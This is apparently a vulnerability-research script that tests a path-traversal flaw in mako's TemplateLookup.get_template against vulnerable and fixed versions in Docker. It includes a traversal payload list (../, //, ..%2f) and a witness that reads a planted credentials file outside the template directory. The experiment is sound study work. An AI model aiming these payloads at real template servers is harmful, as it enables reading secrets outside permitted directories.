"""Path-traversal de-confounding (3-arm) for a PyPI bounded case, mirroring the
class-pollution 3-arm. Bounded regime prediction: the traversal alphabet is universal
(../, //, ..\\, absolute), so a fair delta-blind generator matches delta-aware ->
guard-delta redundant -> the npm bounded transfer extends to a 2nd PyPI regime.

Case: mako TemplateLookup.get_template(uri) path traversal (CVE-2026-41205, the
double-slash `//` bypass of the existing traversal check). Oracle: does the returned
template render a secret file placed OUTSIDE the template directory?

Three arms (same witness, different alphabet):
  aware     : traversal tokens the patch guards (extracted from patch.diff)
  strawman  : generic non-traversal identifiers (no-op ablation, expected FAIL)
  fair-blind: the canonical traversal alphabet every attacker knows, no patch
Run:  python -m deltapov.pypi_probe.pathtrav_deconf
"""
import json
import re
import subprocess
from pathlib import Path

DATASET = Path(__file__).resolve().parents[2] / "dataset" / "pypi"
CASE = "CVE-2026-41205"          # mako
PKG = "mako"

# canonical traversal alphabet (bounded exploit space; universal, no patch needed)
CANON_TRAVERSAL = ["../", "..\\", "//", "///", "..%2f", "/", "\\"]
STRAWMAN = ["file", "name", "path", "value", "tmpl"]


def delta_prefixes(case: str) -> list[str]:
    """Traversal tokens the patch normalizes away (the guard-delta), e.g. leading //
    (lstrip('/')) or backslash (replace('\\','/')). Extracted from the added lines."""
    diff = (DATASET / case / "patch.diff").read_text(encoding="utf-8", errors="replace")
    toks = set()
    for l in diff.splitlines():
        if not l.startswith("+") or l.startswith("+++"):
            continue
        if "lstrip" in l and "/" in l:
            toks.update(["//", "///"])
        if r'replace("\\"' in l or "replace('\\\\'" in l or r'\\' in l:
            toks.add("..\\")
        if "normpath" in l or "realpath" in l or "abspath" in l:
            toks.add("../")
    return sorted(toks) or ["//"]


WITNESS = r'''
import os, tempfile
from mako.lookup import TemplateLookup

ALPHABET = %(alphabet)s
SENTINEL = "%(sentinel)s"

base = tempfile.mkdtemp()
tmpl_dir = os.path.join(base, "app", "templates"); os.makedirs(tmpl_dir)
open(os.path.join(tmpl_dir, "index.html"), "w").write("Hello")
sec_dir = os.path.join(base, "secrets"); os.makedirs(sec_dir)
open(os.path.join(sec_dir, "creds.txt"), "w").write(SENTINEL)

tl = TemplateLookup(directories=[tmpl_dir])
rel = os.path.relpath(os.path.join(sec_dir, "creds.txt"), tmpl_dir)  # ../../secrets/creds.txt

hit = None
for pre in ALPHABET:
    uri = pre + rel
    try:
        t = tl.get_template(uri)
        if SENTINEL in t.render():
            hit = uri; break
    except Exception:
        pass
if hit:
    print("POV_WITNESS:", repr(hit))
    print("POV_RESULT: SUCCESS")
else:
    print("POV_RESULT: FAIL")
'''


def run(version: str, alphabet: list[str], label: str):
    adv = json.loads((DATASET / CASE / "advisory.json").read_text(encoding="utf-8"))
    witness = WITNESS % {"alphabet": json.dumps(alphabet), "sentinel": "PT_SENTINEL_2718"}
    cmd = ["docker", "run", "-i", "--rm", "python:3.11-slim", "sh", "-c",
           f"pip install --quiet {PKG}=={version} 2>/dev/null && python -"]
    r = subprocess.run(cmd, input=witness, capture_output=True, text=True, timeout=300)
    out = r.stdout + r.stderr
    verdict = next((l.split("POV_RESULT:")[1].strip() for l in out.splitlines()
                    if "POV_RESULT:" in l), "NO_VERDICT")
    wit = next((l for l in out.splitlines() if "POV_WITNESS:" in l), "")
    print(f"  [{label:10} {version:8}] {verdict:8} {wit}")
    return verdict


def main():
    adv = json.loads((DATASET / CASE / "advisory.json").read_text(encoding="utf-8"))
    vuln, fixed = adv["version"], adv["fixed_version"]
    aware = sorted(set(delta_prefixes(CASE)) | {"../"})
    arms = {"aware": aware, "strawman": STRAWMAN, "fair-blind": CANON_TRAVERSAL}
    print(f"## Path-traversal 3-arm de-confounding — {PKG} {CASE} ({vuln} -> {fixed})\n")
    print(f"  aware alphabet (Delta+traversal): {aware}")
    print(f"  fair-blind alphabet (canonical) : {CANON_TRAVERSAL}\n")
    results = {}
    for arm, alpha in arms.items():
        v = run(vuln, alpha, f"{arm}/vuln")
        p = run(fixed, alpha, f"{arm}/fix")
        results[arm] = (v, p, v == "SUCCESS" and p != "SUCCESS")
    print("\n## verdicts (PoV = vuln SUCCESS & fix blocked)")
    for arm, (v, p, pov) in results.items():
        print(f"  {arm:11}: vuln={v:8} fix={p:8} -> {'CONFIRMED' if pov else 'INCONCLUSIVE'}")
    aware_ok = results["aware"][2]
    fair_ok = results["fair-blind"][2]
    print(f"\n  de-confounding: aware={'PoV' if aware_ok else 'no'} , "
          f"fair-blind={'PoV' if fair_ok else 'no'} -> "
          f"{'AGREE (Delta redundant, transfer)' if aware_ok == fair_ok and aware_ok else 'DIVERGE'}")


if __name__ == "__main__":
    main()
